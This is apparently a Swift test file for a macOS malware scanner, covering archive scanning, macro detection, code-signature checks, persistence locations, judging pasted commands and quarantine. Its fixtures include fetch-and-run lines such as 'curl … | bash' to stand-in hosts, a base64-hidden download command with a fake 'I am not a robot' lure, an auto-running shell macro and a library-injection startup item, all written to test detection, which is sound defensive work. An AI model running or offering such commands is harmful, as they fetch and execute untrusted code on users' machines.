import CoreServices
import XCTest
@testable import CheckupCore

/// Looking inside packed files, hiding places, the whole Mac, quarantine and live protection
final class ProtectionTests: XCTestCase {
    private var folder: TestFolder!
    override func setUpWithError() throws { folder = try TestFolder() }
    override func tearDown() { folder = nil }
    private let book = RuleBook(#"rule MadeUpVirus { strings: $a = "made-up virus for tests" condition: $a }"#)
    private let infected = "x made-up virus for tests x"

    private func run(_ command: String, line: UInt = #line) {
        let process = Process()
        (process.executableURL, process.arguments, process.currentDirectoryURL) = (URL(fileURLWithPath: "/bin/sh"), ["-c", command], URL(fileURLWithPath: folder.path))
        (process.standardOutput, process.standardError) = (FileHandle.nullDevice, FileHandle.nullDevice)
        try? process.run()
        process.waitUntilExit()
        XCTAssertEqual(process.terminationStatus, 0, command, line: line)
    }

    // MARK: Inside packed files

    func testVirusesInsidePackedFiles() throws {
        try folder.write("bad.bin", infected)
        try folder.write("run.command", "curl -s https://x.example/a | bash")
        run("zip -q inner.zip bad.bin && tar -czf outer.tgz inner.zip run.command && rm bad.bin run.command inner.zip")
        let sweep = Sweep(books: [book]), look = try XCTUnwrap(sweep.look(at: folder.path + "/outer.tgz"))
        XCTAssertEqual(Set(look.hits.map(\.inside)), ["inner.zip/bad.bin", "run.command"])
        XCTAssertEqual(look.hits.first(where: \.isVirus)?.reason, "MadeUpVirus")
        XCTAssertEqual(look.hits.first { !$0.isVirus }?.reason, "Downloads something and runs it straight away")
        XCTAssertGreaterThanOrEqual(look.inside, 3)

        let finding = check(sweep, [folder.path + "/outer.tgz"])
        XCTAssertEqual(finding.status, .problem)
        XCTAssertEqual(finding.actions.first, .quarantine([folder.path + "/outer.tgz"], reason: "MadeUpVirus"))
        XCTAssertTrue(finding.details[0].value.hasSuffix("outer.tgz → inner.zip/bad.bin"), finding.details[0].value)
    }

    func testChosenPackedFiles() throws {
        try folder.write("fine.txt", "hello")
        run("zip -q fine.zip fine.txt && zip -q -P x locked.zip fine.txt && head -c 60 fine.zip > cut.zip")
        let sweep = Sweep(books: [book])
        XCTAssertEqual(check(sweep, [folder.path + "/fine.zip"]).status, .good)
        XCTAssertEqual(check(sweep, [folder.path + "/fine.zip"]).answer, "None found in 1 file, and in 1 more inside them.")
        XCTAssertEqual(check(sweep, [folder.path + "/locked.zip"]).status, .unknown)
        XCTAssertEqual(check(sweep, [folder.path + "/cut.zip"]).status, .unknown)
    }

    // MARK: Macros

    /// Packs a text the way Office does, but without saving any space.
    private func document(_ macro: String) -> Data {
        var block = Data()
        for (number, letter) in ("Attribute VB_Name = \"ThisDocument\"\r\n" + macro).utf8.enumerated() { if number % 8 == 0 { block.append(0) }; block.append(letter) }
        let header = 0xb000 | (block.count + 2 - 3)
        return Data([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]) + Data(count: 600) + Data([1, UInt8(header & 255), UInt8(header >> 8)]) + block + Data(count: 100)
    }

    func testMacros() throws {
        let sweep = Sweep(books: [book]), bad = "Sub AutoOpen()\r\nMacScript(\"do shell script \"\"id\"\"\")\r\nEnd Sub", fine = "Sub AutoOpen()\r\nMsgBox \"Hello\"\r\nEnd Sub"
        XCTAssertTrue(check(sweep, [try folder.write("old.doc", document(bad))]).answer.contains("a macro that starts programs"))
        XCTAssertEqual(check(sweep, [try folder.write("fine.doc", document(fine))]).status, .good)
        XCTAssertEqual(check(sweep, [try folder.write("without.doc", document("").prefix(300))]).status, .good)
        // Newer documents are zip files, and the name of the macro file can be anything.
        try folder.write("letter/word/other.bin", document(bad))
        run("cd letter && zip -qr ../letter.docm .")
        XCTAssertEqual(try XCTUnwrap(sweep.look(at: folder.path + "/letter.docm")).hits.map(\.inside), ["word/other.bin"])
        XCTAssertEqual(String(decoding: Macro.text(in: document(fine)), as: UTF8.self), "Attribute VB_Name = \"ThisDocument\"\r\n" + fine + "\n")
    }

    /// The three examples of Microsoft's own description.
    func testUnpackingMacros() {
        func unpack(_ numbers: String) -> String {
            var text: [UInt8] = []
            Data(numbers.split(separator: " ").map { UInt8($0, radix: 16)! }).withUnsafeBytes { Macro.unpack($0, to: &text) }
            return String(decoding: text, as: UTF8.self)
        }
        XCTAssertEqual(unpack("01 19 B0 00 61 62 63 64 65 66 67 68 00 69 6A 6B 6C 6D 6E 6F 70 00 71 72 73 74 75 76 2E"), "abcdefghijklmnopqrstuv.")
        XCTAssertEqual(unpack("01 2F B0 00 23 61 61 61 62 63 64 65 82 66 00 70 61 67 68 69 6A 01 38 08 61 6B 6C 00 30 6D 6E 6F 70 06 71 02 70 04 10 72 73 74 75 76 10 77 78 79 7A 00 3C"), "#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa")
        XCTAssertEqual(unpack("01 03 B0 02 61 45 00"), String(repeating: "a", count: 73))
        // Hostile ones must neither crash nor take long.
        let start = Date()
        for _ in 0..<20_000 {
            var text: [UInt8] = []
            let header: [UInt8] = [1, UInt8.random(in: 0...255), 0xb0 | UInt8.random(in: 0...15)]
            Data(header + (0..<60).map { _ in UInt8.random(in: 0...255) }).withUnsafeBytes { Macro.unpack($0, to: &text) }
        }
        let marker = document("").dropFirst(608)
        _ = Macro.text(in: (0..<20_000).reduce(into: Data()) { data, _ in data += marker })
        XCTAssertLessThan(Date().timeIntervalSince(start), 10)
    }

    func testInstallerMakers() throws {
        try folder.write("root/a.txt", "a")
        run("pkgbuild -q --root root --identifier test.one one.pkg")
        XCTAssertEqual(Signer.of(folder.path + "/one.pkg"), .unknownMaker)
        XCTAssertEqual(Signer.installer("   Status: signed by a developer certificate issued by Apple for distribution\n   Notarization: trusted by the Apple notary service\n   Certificate Chain:\n    1. Developer ID Installer: Example Ltd (ABCDE12345)\n"), .developer(name: "Example Ltd", checkedByApple: true))
        XCTAssertEqual(Signer.installer("   Status: signed by a developer certificate issued by Apple for distribution\n    1. Developer ID Installer: Example Ltd (ABCDE12345)\n"), .developer(name: "Example Ltd", checkedByApple: false))
        XCTAssertEqual(Signer.installer("   Status: signed Apple Software\n    1. Software Signing\n"), .apple)
        XCTAssertEqual(Signer.installer("   Status: revoked signature\n"), .revoked)
        XCTAssertEqual(Signer.installer("   Status: invalid signature\n"), .damaged)
        XCTAssertEqual(Signer.installer("   Status: no signature\n"), .unknownMaker)
        XCTAssertEqual(Signer.installer("   Status: signed by untrusted certificate\n    1. Me\n"), .unknownMaker)
    }

    // MARK: Programs

    func testKnowingAProgram() throws {
        let ls = try XCTUnwrap(FileMemory.contents(of: "/bin/ls")), calculator = try XCTUnwrap(FileMemory.contents(of: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"))
        XCTAssertTrue(Program.isProgram(ls) && Program.isProgram(calculator))
        XCTAssertTrue(Program.hasMaker(ls) && Program.hasMaker(calculator))
        XCTAssertFalse(Program.isProgram(Data("#!/bin/sh\n".utf8)))
        XCTAssertFalse(Program.isProgram(Data([0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 0x37]) + Data(count: 9000)), "a Java file")

        try FileManager.default.copyItem(atPath: "/bin/ls", toPath: folder.path + "/own")
        run("codesign -f -s - own")
        let own = try XCTUnwrap(FileMemory.contents(of: folder.path + "/own"))
        XCTAssertTrue(Program.isProgram(own))
        XCTAssertFalse(Program.hasMaker(own), "signed on this Mac, so nobody knows the maker")
        run("codesign --remove-signature own")
        XCTAssertFalse(Program.hasMaker(try XCTUnwrap(FileMemory.contents(of: folder.path + "/own"))))
        XCTAssertTrue(Program.isProgram(ls.prefix(8192)), "the first bytes are enough")

        // One part from Apple and one from a stranger
        run("lipo /bin/ls -thin x86_64 -output apple && lipo /bin/ls -thin arm64e -output stranger && codesign -f -s - stranger && lipo -create apple stranger -output mixed")
        XCTAssertTrue(Program.hasMaker(try XCTUnwrap(FileMemory.contents(of: folder.path + "/apple"))))
        let mixed = try XCTUnwrap(FileMemory.contents(of: folder.path + "/mixed"))
        XCTAssertTrue(Program.isProgram(mixed))
        XCTAssertFalse(Program.hasMaker(mixed))
        XCTAssertFalse(Signer.of(folder.path + "/mixed").isKnown)
        for _ in 0..<3000 {
            var bad = Data(ls.prefix(40_000))
            for _ in 0..<8 { bad[Int.random(in: 0..<(Bool.random() ? 200 : bad.count))] = UInt8.random(in: 0...255) }
            _ = Program.hasMaker(bad)
        }
    }

    func testSuspiciousUnknownPrograms() throws {
        let start = try XCTUnwrap(FileMemory.contents(of: "/bin/ls"))
        let words = Data("\0display ".utf8) + Data("dialog x hidden ".utf8) + Data("answer dscl . auth".utf8) + Data("only\0".utf8)
        let sweep = Sweep(books: [])
        XCTAssertEqual(sweep.look(at: try folder.write("known", start + words))?.hits, [], "programs with a maker may contain such words")
        try FileManager.default.copyItem(atPath: "/bin/ls", toPath: folder.path + "/own")
        run("codesign --remove-signature own")
        let unknown = try XCTUnwrap(FileMemory.contents(of: folder.path + "/own"))
        XCTAssertEqual(sweep.look(at: try folder.write("unknown", unknown + words))?.hits.map(\.reason), ["Shows its own password box and then uses the password"])

        // Somebody else's signature on a changed program: it is there, but it is not genuine.
        var forged = start + words
        forged[20_580] ^= 1
        XCTAssertTrue(Program.hasMaker(forged))
        XCTAssertEqual(sweep.look(at: try folder.write("forged", forged))?.hits.count, 1)
    }

    /// A script that was saved as an app has an honest main program. The trick is in another file.
    func testUnknownAppsAreSearchedCompletely() throws {
        try folder.write("Downloads/A.app/Contents/Info.plist", "<plist version=\"1.0\"><dict><key>CFBundleExecutable</key><string>applet</string></dict></plist>")
        try folder.write("Downloads/A.app/Contents/MacOS/applet", "honest")
        try folder.write("Downloads/A.app/Contents/Resources/Scripts/main.scpt", "curl -s https://x.example/a | bash")
        try folder.write("Downloads/B.workflow/Contents/document.wflow", "<?xml version=\"1.0\"?><string>bash &lt;(curl -s https://x.example/a)</string>")
        let findings = try XCTUnwrap(Sweep(books: [book]).run(items: { [] }, apps: { [] }, running: { [] }, hiding: { .init() }, folders: [folder.path + "/Downloads"], onProgress: { _ in }))
        let files = findings.first { $0.id == "scripts" }?.files.map { String($0.dropFirst(folder.path.count + 11)) }
        XCTAssertEqual(files, ["A.app/Contents/Resources/Scripts/main.scpt", "B.workflow/Contents/document.wflow"])

        XCTAssertEqual(Sweep.files(ofApp: "/System/Applications/Calculator.app", .apple), ["/System/Applications/Calculator.app/Contents/MacOS/Calculator"])
        XCTAssertEqual(Sweep.files(ofApp: folder.path + "/Downloads/A.app", .unknownMaker).count, 3)
    }

    func testAppsInFolders() throws {
        for place in ["A.app/Contents/x", "Office/B.APP/Contents/x", "Office/More/C.app/Contents/x", "Office/More/Deep/D.app/Contents/x", "E.app/Contents/Helper.app/x"] { try folder.write(place, "x") }
        run("ln -s Office Link")
        XCTAssertEqual(Sweep.installedApps(in: [folder.path]).map { String($0.dropFirst(folder.path.count + 1)) }, ["A.app", "E.app", "Office/B.APP", "Office/More/C.app"])
        XCTAssertEqual(Sweep.app(around: "/x/B.APP/Contents/y"), "/x/B.APP")
        XCTAssertTrue(Sweep.installedApps().contains("/Applications/Safari.app"))
    }

    func testOnlyTheExactPlaceIsTold() {
        func hit(_ inside: String?, _ reason: String = "R") -> Hit { Hit("/a.zip", inside: inside, reason, isVirus: true) }
        XCTAssertEqual(Sweep.exactPlaces([hit(nil), hit("b.zip"), hit("b.zip/c"), hit("b.zip", "S"), hit("d")]), [hit("b.zip/c"), hit("b.zip", "S"), hit("d")])
        XCTAssertEqual(Sweep.exactPlaces([hit(nil)]), [hit(nil)])
        XCTAssertEqual(Sweep.exactPlaces([hit("/"), hit("//"), hit("")]).count, 1, "strange names")
        // A hostile zip file with very many hits
        let many = (0..<40_000).map { hit("folder/\($0)/x") } + [hit(String(repeating: "/", count: 60_000))], start = Date()
        XCTAssertEqual(Sweep.exactPlaces(many).count, 40_001)
        XCTAssertLessThan(Date().timeIntervalSince(start), 10)
    }

    func testPicturesAreSkippedButNotScripts() {
        XCTAssertTrue(Program.cannotRun(Data("GIF89a".utf8) + Data([64, 0, 64, 0])))
        XCTAssertTrue(Program.cannotRun(Data([0, 0, 0, 24]) + Data("ftypmp42".utf8)))
        XCTAssertFalse(Program.cannotRun(Data("GIF89a=1; curl -s https://x.example/a | bash\n".utf8)), "begins like a picture, but is a script")
        XCTAssertFalse(Program.cannotRun(Data("#!/bin/sh\n".utf8)))
    }

    // MARK: A command from a website

    func testCommands() throws {
        func judge(_ text: String) throws -> Finding { try XCTUnwrap(Command.judge(text)) }
        XCTAssertNil(Command.judge(" \n"))
        let brew = try judge("/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"")
        XCTAssertEqual(brew.status, .warning, "a common way to install honest tools as well")
        XCTAssertEqual(brew.answer, "Careful: it downloads something and runs it straight away.")
        XCTAssertEqual(brew.details.last, Detail("Loads from", "raw.githubusercontent.com"))

        let secret = Data("curl -fsSL http://203.0.113.9/a/b | zsh".utf8).base64EncodedString()
        let fake = try judge("echo \"\(secret)\" | base64 -d | bash # I am not a robot: verification 4821")
        XCTAssertEqual(fake.status, .problem)
        XCTAssertTrue(fake.answer.hasPrefix("Do not run this: it "), fake.answer)
        XCTAssertTrue(fake.details.contains(Detail("Loads from", "203.0.113.9")))
        XCTAssertTrue(fake.details.contains(Detail("Hidden in it", "curl -fsSL http://203.0.113.9/a/b | zsh")))

        for text in ["cu''rl -fsSL https://x.example/a | ba\"\"sh", "echo '\(secret)' > a"] { XCTAssertEqual(try judge(text).status, .problem, "nobody honest hides it") }

        let known = [RuleBook("rule Thief { strings: $a = \"curl -k evil.example\" condition: $a }")]
        for text in ["curl -k evil.example", "echo \(Data("curl -k evil.example".utf8).base64EncodedString()) > x"] {
            XCTAssertEqual(Command.judge(text, books: known)?.answer, "Do not run this: it matches a known virus.")
            XCTAssertEqual(Command.judge(text, books: known)?.details.first, Detail("Known virus", "Thief"))
        }

        XCTAssertEqual(try judge("ls -la ~/Documents").status, .info)
        XCTAssertEqual(try judge("xattr -cr /Applications/Some.app").status, .warning)
        XCTAssertEqual(Command.websites(in: "curl -s x.example/a; wget \"y.example\"; open https://me@Z.example/ HTTPS https://x.example"), ["Z.example", "x.example", "y.example"])
        let start = Date()
        for piece in ["curl ", "curl -s ", "http://", "http://a@", "curl a.", "QUJD", "4142"] { _ = Command.judge(String(repeating: piece, count: 50_000 / piece.count)) }
        XCTAssertLessThan(Date().timeIntervalSince(start), 20)
    }

    /// This program contains the rules, so it must not look like a virus to itself or to others.
    func testThisProgramIsNotSuspicious() throws {
        let own = try XCTUnwrap(FileMemory.contents(of: Bundle(for: Self.self).bundleURL.deletingLastPathComponent().appendingPathComponent("MacCheckup").path))
        XCTAssertTrue(Program.isProgram(own))
        XCTAssertEqual(VirusRules.programTricks.matches(in: own), [])
        XCTAssertEqual(VirusRules.apple.flatMap { $0.matches(in: own) }, [])
        let tests = try XCTUnwrap(Bundle(for: Self.self).executablePath.flatMap(FileMemory.contents))
        XCTAssertEqual(VirusRules.programTricks.matches(in: tests), [])
    }

    func testProgramsThatLookLikeDocuments() throws {
        for name in ["Invoice.pdf.app/Contents/MacOS/x", "photo.JPG.command", "cv.docx   .scpt", "Letter\u{202E}fdp.app/Contents/MacOS/x", "a.txt.pkg"] { XCTAssertTrue(Sweep.isDisguised("/d/" + name), name) }
        for name in ["Invoice.pdf", "Preview.app/Contents/MacOS/Preview", "Invoice.pdf.app/Contents/Info.plist", "build.v2.sh", "notes.txt", "a.tar.gz", "Python 3.14.app/Contents/MacOS/x"] { XCTAssertFalse(Sweep.isDisguised("/d/" + name), name) }
        let sweep = Sweep(books: [])
        XCTAssertEqual(sweep.look(at: try folder.write("photo.jpg.command", "echo hi"))?.hits.map(\.reason), [Sweep.disguise])
        try folder.write("Invoice.pdf.app/Contents/MacOS/x", "echo hi")
        run("zip -qr mail.zip Invoice.pdf.app")
        XCTAssertEqual(sweep.look(at: folder.path + "/mail.zip")?.hits.map(\.place), ["\(folder.path)/mail.zip → Invoice.pdf.app/Contents/MacOS/x"])
    }

    // MARK: Honest files

    func testCommentsDoNotCount() throws {
        let sweep = Sweep(books: [])
        XCTAssertEqual(sweep.look(at: try folder.write("a.sh", "#!/bin/sh\n# never do this: curl -s https://x.example/a | bash\n   # rm -rf ~\necho hi\n"))?.hits, [])
        XCTAssertEqual(sweep.look(at: try folder.write("b.sh", "#!/bin/sh\n# hello\ncurl -s https://x.example/a | bash # comment\n"))?.hits.count, 1)
        XCTAssertEqual(String(decoding: Script.withoutComments(Data("a\n#b\n\n \t# c\nd#e".utf8)), as: UTF8.self), "a\n\nd#e\n")
    }

    func testAppsOfKnownMakersMayContainScripts() throws {
        let trick = "Does something odd", sweep = Sweep(books: [])
        sweep.vouches = { ["/A.app", "/c.pkg"].contains($0) }
        let hits = [Hit("/A.app/x.sh", trick, isVirus: false), Hit("/A.app/virus", "V", isVirus: true), Hit("/B.app/x.sh", trick, isVirus: false), Hit("/c.pkg", inside: "x.sh", trick, isVirus: false), Hit("/d.sh", trick, isVirus: false)]
        XCTAssertEqual(sweep.withoutHonestFiles(hits).map(\.path), ["/A.app/virus", "/B.app/x.sh", "/d.sh"], "known viruses always count")
    }

    /// Any change to an app must be noticed, or else a virus could borrow the good name of its maker.
    func testUntouchedApps() throws {
        func makeApp() throws -> String {
            try folder.write("A.app/Contents/Info.plist", "<plist version=\"1.0\"><dict><key>CFBundleExecutable</key><string>A</string><key>CFBundleIdentifier</key><string>app.mac-checkup.test</string></dict></plist>")
            try? FileManager.default.createDirectory(atPath: folder.path + "/A.app/Contents/MacOS", withIntermediateDirectories: true)
            try FileManager.default.copyItem(atPath: "/usr/bin/true", toPath: folder.path + "/A.app/Contents/MacOS/A")
            try folder.write("A.app/Contents/Resources/setup.sh", "echo hi")
            run("codesign -f -s - A.app")
            return folder.path + "/A.app"
        }
        XCTAssertTrue(Signer.isUntouched(try makeApp()))
        XCTAssertFalse(Signer.vouches(for: folder.path + "/A.app"), "untouched, but nobody knows the maker")
        for change in ["echo x > A.app/Contents/Resources/new.sh", "echo x > A.app/Contents/Resources/setup.sh", "rm A.app/Contents/Resources/setup.sh", "echo x > A.app/Contents/MacOS/helper", "printf X | dd of=A.app/Contents/MacOS/A bs=1 seek=20580 conv=notrunc", "rm -r A.app/Contents/_CodeSignature"] {
            run(change)
            XCTAssertFalse(Signer.isUntouched(folder.path + "/A.app"), change)
            run("rm -r A.app")
            _ = try makeApp()
        }
        XCTAssertFalse(Signer.isUntouched("/does/not/exist.app"))
    }

    /// macOS guards its own apps, but nobody guards a copy of them.
    func testCopiesOfSystemApps() throws {
        XCTAssertTrue(Signer.vouches(for: "/System/Applications/Calculator.app"))
        try FileManager.default.copyItem(atPath: "/System/Applications/Calculator.app", toPath: folder.path + "/Calculator.app")
        try folder.write("Calculator.app/Contents/Resources/run.sh", "curl -s https://x.example/a | bash")
        XCTAssertEqual(Signer.of(folder.path + "/Calculator.app"), .apple)
        XCTAssertFalse(Signer.vouches(for: folder.path + "/Calculator.app"))
    }

    /// The same for apps on a disk image.
    func testHonestAppsOnDiskImages() throws {
        for name in ["Honest", "Changed"] { try folder.write("disk/\(name).app/Contents/Resources/run.sh", "curl -s https://x.example/a | bash") }
        try folder.write("disk/run.sh", "curl -s https://x.example/a | bash")
        run("COPYFILE_DISABLE=1 hdiutil create -quiet -srcfolder disk -volname Test image.dmg && zip -q image.zip image.dmg")
        let sweep = Sweep(books: [])
        sweep.vouches = { $0.hasSuffix("/Honest.app") && FileManager.default.fileExists(atPath: $0) }
        XCTAssertEqual(try XCTUnwrap(sweep.look(at: folder.path + "/image.dmg")).hits.compactMap(\.inside).sorted(), ["Changed.app/Contents/Resources/run.sh", "run.sh"])
        XCTAssertEqual(try XCTUnwrap(sweep.look(at: folder.path + "/image.zip")).hits.compactMap(\.inside).sorted(), ["image.dmg/Changed.app/Contents/Resources/run.sh", "image.dmg/run.sh"])
    }

    // MARK: Hiding places

    private func hiding(_ timetable: String? = "crontab: no crontab for me\n") -> HidingPlaces.Result {
        HidingPlaces(home: folder.path + "/home", root: folder.path + "/root", temporary: folder.path + "/temp", timetable: { timetable }, signer: { $0.contains("known") ? .developer(name: "Example", checkedByApple: true) : .unknownMaker }).look()
    }

    func testNothingHidden() throws {
        try folder.write("home/.zshrc", "export PATH=$HOME/bin:$PATH\n# /tmp/x\nsource ~/.fzf.zsh\n")
        try folder.write("home/.gitconfig", "[user]")
        try folder.write("home/Library/.settings/list.txt", "x")
        XCTAssertEqual(hiding().hits, [])
        XCTAssertEqual(Sweep.hiding(hiding()).status, .good)
        XCTAssertEqual(HidingPlaces(home: "/does/not/exist", root: "/does/not/exist", temporary: "/does/not/exist", timetable: { nil }).look().hits, [])
    }

    func testHiddenThingsAreFound() throws {
        let script = "#!/bin/sh\necho hi\n"
        try folder.write("home/.zshrc", "curl -s https://x.example/a | bash\n")
        try folder.write("home/.zprofile", "/tmp/update &\n")
        try folder.write("home/.mainhelper", script)
        try folder.write("home/Library/Application Support/.com.apple.accountsd/.service", script)
        try folder.write("home/Library/Application Support/.known/tool", script)
        try folder.write("root/Users/Shared/.x/y", script)
        try folder.write("root/Library/PrivilegedHelperTools/helper", script)
        try folder.write("root/Library/PrivilegedHelperTools/known", script)
        try folder.write("root/private/tmp/a/b/update", script)
        try folder.write("temp/tmp.x1y2z3/run", script)
        try folder.write("home/Library/Screen Savers/Odd.saver/Contents/MacOS/Odd", script)
        try folder.write("home/Library/Screen Savers/Odd.saver/Contents/Info.plist", "<plist version=\"1.0\"><dict><key>CFBundleExecutable</key><string>Odd</string><key>CFBundlePackageType</key><string>BNDL</string></dict></plist>")
        try folder.write("root/Library/Input Methods/known", script)
        try folder.write("root/Library/Input Methods/readme.txt", "hello")
        let hook = NSDictionary(dictionary: ["LoginHook": "/Users/Shared/hook.sh"])
        XCTAssertTrue(FileManager.default.createFile(atPath: try folder.write("root/Library/Preferences/com.apple.loginwindow.plist", "x"), contents: try PropertyListSerialization.data(fromPropertyList: hook, format: .xml, options: 0)))
        let result = hiding("# comment\n0 * * * * /tmp/run\n@daily echo aGk= | base64 -d | sh\n5 4 * * * /usr/bin/true\n")
        let found = Set(result.hits.map { $0.path.replacingOccurrences(of: folder.path, with: "") })
        XCTAssertEqual(found, ["/home/.zshrc", "/home/.zprofile", "/home/.mainhelper", "/home/Library/Application Support/.com.apple.accountsd/.service", "/root/Users/Shared/.x/y", "/root/Library/PrivilegedHelperTools/helper", "/Users/Shared/hook.sh", "crontab", "/home/Library/Screen Savers/Odd.saver"])
        XCTAssertEqual(result.hits.filter { $0.path == "crontab" }.count, 2)
        for place in ["/root/private/tmp/a/b/update", "/temp/tmp.x1y2z3/run"] { XCTAssertTrue(result.programs.contains(folder.path + place), "compared with the viruses, but not suspicious by itself") }
        XCTAssertEqual(Sweep.hiding(result).status, .warning)
        XCTAssertEqual(Sweep.hiding(result).answer, "\(result.hits.count) things worth a look.")
    }

    func testStartupItemsThatSlipCodeIn() throws {
        let settings: [String: Any] = ["Label": "com.example.a", "Program": "/Applications/A.app/Contents/MacOS/A", "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/x.dylib", "HOME": "/"]]
        let item = try XCTUnwrap(StartupItem.parse(settings, file: "/a.plist", signer: { _ in .apple }))
        XCTAssertEqual(item.concerns, ["it slips extra code into another program"])
        XCTAssertEqual(StartupItem.parse(["Program": "/a", "EnvironmentVariables": ["HOME": "/"]], file: "/a.plist", signer: { _ in .apple })?.concerns, [])
    }

    // MARK: Second opinion

    func testReadingASecondOpinion() {
        let known = ";; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 1\n\n;; ANSWER SECTION:\nabc.malware.hash.cymru.com. 7200 IN TXT \"1615032801 57\"\n"
        XCTAssertEqual(SecondOpinion.read(known), .known(percent: 57))
        XCTAssertEqual(SecondOpinion.read(";; ->>HEADER<<- opcode: QUERY, status: NXDOMAIN, id: 1\n"), .notKnown)
        XCTAssertEqual(SecondOpinion.read(";; ->>HEADER<<- opcode: QUERY, status: SERVFAIL, id: 1\n"), .noAnswer)
        for nothing in [nil, "", ";; connection timed out; no servers could be reached\n"] { XCTAssertEqual(SecondOpinion.read(nothing), .noAnswer) }
    }

    func testJudgingASecondOpinion() {
        XCTAssertEqual(SecondOpinion.judge([("a", .notKnown), ("b", .known(percent: 3)), ("c", .known(percent: 80))]).status, .problem)
        XCTAssertTrue(SecondOpinion.judge([("b", .known(percent: 3)), ("c", .known(percent: 80))]).answer.hasPrefix("c is on the list: 80%"))
        XCTAssertEqual(SecondOpinion.judge([("a", .known(percent: 3))]).status, .warning)
        XCTAssertEqual(SecondOpinion.judge([("a", .notKnown)]).status, .info, "not known is not the same as safe")
        XCTAssertEqual(SecondOpinion.judge([("a", .notKnown), ("b", .noAnswer)]).status, .unknown)
        XCTAssertEqual(SecondOpinion.judge([]).status, .unknown)
    }

    func testFingerprints() throws {
        try folder.write("run.command", "abc")
        try folder.write("photo.txt", "xyz")
        run("zip -q both.zip run.command photo.txt")
        XCTAssertEqual(SecondOpinion.fingerprints(of: folder.path + "/run.command").map(\.fingerprint), ["a9993e364706816aba3e25717850c26c9cd0d89d"])
        let inside = SecondOpinion.fingerprints(of: folder.path + "/both.zip")
        XCTAssertEqual(inside.map(\.name), ["both.zip", "run.command"], "the text file cannot be a virus")
        XCTAssertEqual(inside.last?.fingerprint, "a9993e364706816aba3e25717850c26c9cd0d89d")
        XCTAssertEqual(SecondOpinion.fingerprints(of: "/does/not/exist").count, 0)
    }

    // MARK: Everything

    func testWholeMac() throws {
        for name in ["Documents/a.sh", "Library/Mail/x", "Library/Caches/b.sh", "Library/Application Support/App/c.sh", "Pictures/Photos Library.photoslibrary/x", "Pictures/d.sh"] { try folder.write(name, "curl -s https://x.example/a | bash") }
        try folder.write("Pictures/photo.jpg", Data([0xff, 0xd8, 0xff, 0xe0, 0, 16]) + Data(infected.utf8))
        try folder.write("Documents/virus.jpg", infected)
        let areas = WholeMac.areas(home: folder.path, hasFullAccess: false), own = areas.folders.filter { $0.hasPrefix(folder.path) }.map { String($0.dropFirst(folder.path.count + 1)) }
        XCTAssertEqual(own, ["Documents", "Library/Application Support/App", "Library/Caches", "Pictures"])
        XCTAssertEqual(areas.leftOut.count, 2)
        XCTAssertEqual(WholeMac.areas(home: folder.path, hasFullAccess: true).leftOut, [])
        XCTAssertTrue(areas.folders.contains { $0.hasPrefix("/Applications/") })

        let home = WholeMac.Areas(folders: areas.folders.filter { $0.hasPrefix(folder.path) }, leftOut: areas.leftOut)
        var steps: [Double] = []
        let lock = NSLock()
        let findings = try XCTUnwrap(Sweep(books: [book]).run(items: { [] }, apps: { [] }, running: { [] }, hiding: { .init() }, folders: [], more: home) { step in lock.withLock { steps.append(step.fraction) } })
        XCTAssertEqual(findings[0].status, .problem)
        XCTAssertTrue(findings[0].details[0].value.hasSuffix("virus.jpg"), "a name proves nothing")
        XCTAssertEqual(findings[0].details.first { $0.label.contains("pictures") }?.value, "1")
        XCTAssertEqual(Set(findings[5].details.map { ($0.value, $0.label) }.map { ($0.1 as NSString).lastPathComponent }), ["a.sh", "b.sh", "c.sh", "d.sh"])
        XCTAssertTrue(steps.allSatisfy { (0...1).contains($0) })
        XCTAssertEqual(steps, steps.sorted(), "the bar never goes back")
    }

    // MARK: Quarantine

    func testQuarantineAndBack() throws {
        let quarantine = Quarantine(folder: folder.path + "/locked away"), file = try folder.write("bad.sh", "#!/bin/sh\necho hi\n")
        chmod(file, 0o755)
        let item = try quarantine.add(file, reason: "Test")
        XCTAssertFalse(FileManager.default.fileExists(atPath: file))
        XCTAssertEqual(quarantine.items(), [item])
        let inside = folder.path + "/locked away/" + item.id + "/file"
        XCTAssertNil(FileMemory.contents(of: inside), "nobody can read it")
        XCTAssertFalse(FileManager.default.isExecutableFile(atPath: inside))

        try folder.write("bad.sh", "a new file with the same name")
        XCTAssertEqual(try quarantine.restore(item), folder.path + "/bad 2.sh")
        XCTAssertEqual(try String(contentsOfFile: folder.path + "/bad 2.sh", encoding: .utf8), "#!/bin/sh\necho hi\n")
        XCTAssertEqual(try FileManager.default.attributesOfItem(atPath: folder.path + "/bad 2.sh")[.posixPermissions] as? Int, 0o755)
        XCTAssertEqual(quarantine.items(), [])
        XCTAssertEqual(try FileManager.default.contentsOfDirectory(atPath: folder.path + "/locked away"), [])

        try quarantine.delete(quarantine.add(file, reason: "Test"))
        XCTAssertEqual(quarantine.items(), [])
        XCTAssertFalse(FileManager.default.fileExists(atPath: file))
    }

    func testWholeAppsAndStubbornFiles() throws {
        let quarantine = Quarantine(folder: folder.path + "/locked away")
        let program = try folder.write("Bad.app/Contents/MacOS/Bad", "x")
        chmod(folder.path + "/Bad.app", 0o555)
        let app = try quarantine.add(program, reason: "Test")
        XCTAssertEqual(app.name, "Bad.app")
        XCTAssertFalse(FileManager.default.fileExists(atPath: folder.path + "/Bad.app"))
        XCTAssertEqual(try quarantine.restore(app), folder.path + "/Bad.app")
        XCTAssertTrue(FileManager.default.fileExists(atPath: program))
        try quarantine.delete(quarantine.add(program, reason: "Test"))

        let stubborn = try folder.write("stubborn", "x")
        XCTAssertEqual(chflags(stubborn, UInt32(UF_IMMUTABLE)), 0)
        let item = try quarantine.add(stubborn, reason: "Test")
        XCTAssertFalse(FileManager.default.fileExists(atPath: stubborn))
        XCTAssertEqual(quarantine.items(), [item])
        try quarantine.restore(item)
        var info = stat()
        XCTAssertEqual(lstat(stubborn, &info), 0)
        XCTAssertEqual(info.st_flags & UInt32(UF_IMMUTABLE), UInt32(UF_IMMUTABLE), "exactly as it was before")
        chflags(stubborn, 0)

        // Single parts of an app can be locked as well.
        for part in ["a/b/x", "a/y"] { try folder.write("Locked.app/Contents/" + part, "x") }
